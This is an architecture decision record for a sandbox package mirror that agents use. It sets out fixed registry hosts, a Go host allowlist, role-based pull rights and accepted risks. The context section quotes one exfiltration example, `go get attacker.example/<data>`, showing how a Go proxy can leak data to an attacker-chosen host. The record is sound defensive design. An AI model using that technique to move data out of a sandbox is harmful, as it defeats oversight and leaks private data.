# ADR-0021: One package mirror that fetches on demand from fixed registries

- **Status:** Accepted
- **Date:** 2026-12-20
- **Changed:** 2026-12-30, TASK-63.5
- **Deciders:** Martin Starch

## Context

Sandboxes have no internet access ([ADR-0005](0005-run-pilot-sandboxes-with-gvisor-on-a-separate-server.md)), but builds need packages. A mirror that fetches whatever it is asked for is a way out for private data (T10): a Go proxy contacts the host in the module path, so `go get attacker.example/<data>` delivers the data. It is also a way in for malicious packages (T15), and a place where one run could leave something for the next (T23).

The safest mirror would serve only what a lock file on `main` names. **The owner decided otherwise on 2026-12-20:** agents pull packages on demand, because work would slow to a crawl if every new package stopped the automation.

## Decision

**One service, `package-mirror`, fetches packages on demand from fixed registry addresses and keeps the files of fixed versions. It is a stock nginx with a configuration file. A run either reaches it or not, depending on who started the run.**

| Ecosystem | Tools tested | Fetched from |
| --- | --- | --- |
| Go | `go` | `proxy.golang.org` and `sum.golang.org`, only modules on hosts in [go-hosts.conf](../../deploy/package-mirror/go-hosts.conf) |
| npm | `npm`, `pnpm` | `registry.npmjs.org` |
| Python | `uv` | `pypi.org`, `files.pythonhosted.org` |
| .NET | `dotnet` | `api.nuget.org` |
| Facts about packages, for tada's gate | None in a sandbox | `api.deps.dev` ([ADR-0044](0044-a-gate-for-new-packages-asks-deps-dev-through-the-mirror.md)) |

Everything else is refused: other ecosystems, private registries, dependencies from a git address, and toolchains.

1. **A request never chooses a host.** The address is built from a pattern that allows only the characters of package names.
2. **Go modules need a known host.** Google's proxy contacts an unknown host by itself. A host is added by a pull request when a repository needs it and outsiders cannot read its logs.
3. **Nothing else of a request goes on:** no query, header or body. So a run cannot influence what is kept.
4. **An answer leads only back to the mirror.** Pages of PyPI and NuGet name the address of the registry, and the mirror puts its own there. It writes the index of NuGet itself, which names only what it serves: packages, their versions, known vulnerabilities, and the certificates with which nuget.org signs. Search and publishing are not in it.
5. **Only files that never change are kept.** Lists of versions are fetched again every time.
6. **Each pulled package is an event** in the log of the mirror.

### Who may pull

- **An agent installs a package as usual,** with `go get`, `npm install` or `uv add`. No person is asked during the run. The gates check the new package, and it is part of the change that a person decides about.
- **The right belongs to a role** of [ADR-0019](0019-dex-for-people-and-own-credentials-for-each-run.md), at first only `admin`. tada looks it up when a run begins, for the person who started the run or released its item. A run that no person started or released, such as one from a schedule, does not have it.
- **Without the right, the forwarder of the run does not lead to the mirror.** There is no token that code in the sandbox could steal. The run still has the locked dependencies of `main`.
- **The gates of a run have the same right as the run,** or they could not install what it added.

## Consequences

- **The agent is not stopped by a missing package,** which is the purpose.
- **Accepted risk: an agent can install a malicious package.** Its code runs in a sandbox without secrets and without another way out. The danger is the pull request.
- **Accepted risk: small leaks remain.** The registries see every name that is asked for. The owner of a public package sees how often it is downloaded, which could carry a few bits.
- **A Go module on an unlisted host fails** with a message that names the list.
- **`dotnet` refuses a package that nuget.org did not sign,** also when it comes from the mirror.
- **No code of our own,** but nginx patterns that must stay correct. `make mirror-test` covers them, also the preview feature that `uv` needs.

## Alternatives considered

- **Only what lock files on `main` name.** The mirror would need no internet at all. Rejected by the owner: a new package would need a pull request by a person first.
- **Athens, Verdaccio and a PyPI proxy:** established, but three services. Athens can refuse by host, but its filter is deprecated.
- **[git-pkgs/proxy](https://github.com/git-pkgs/proxy):** one program for all ecosystems. We found no list of allowed Go hosts in it, and its author calls it a side project.
- **Nexus Repository Community Edition:** covers all four, but is a large Java service, and its free edition limits components and requests.
- **A mirror of our own in Go:** more code to maintain for the same result.
- **A tool `pull_package`,** which checks the age and vulnerabilities of a package before it fetches it. Rejected by the owner: the gate of [ADR-0044](0044-a-gate-for-new-packages-asks-deps-dev-through-the-mirror.md) checks the same before a person sees the change. The price is that a bad package can run in the sandbox first, which is the accepted risk above.
- **A run token for the mirror:** every package manager would need it in its own configuration, where code in the sandbox can read it.

## Revisit trigger

- A second person starts runs.
- An agent installs a malicious package, or one that does not exist under the intended name.
- Runs fail often because a Go host is missing from the list.
- A repository needs a private registry or another ecosystem.
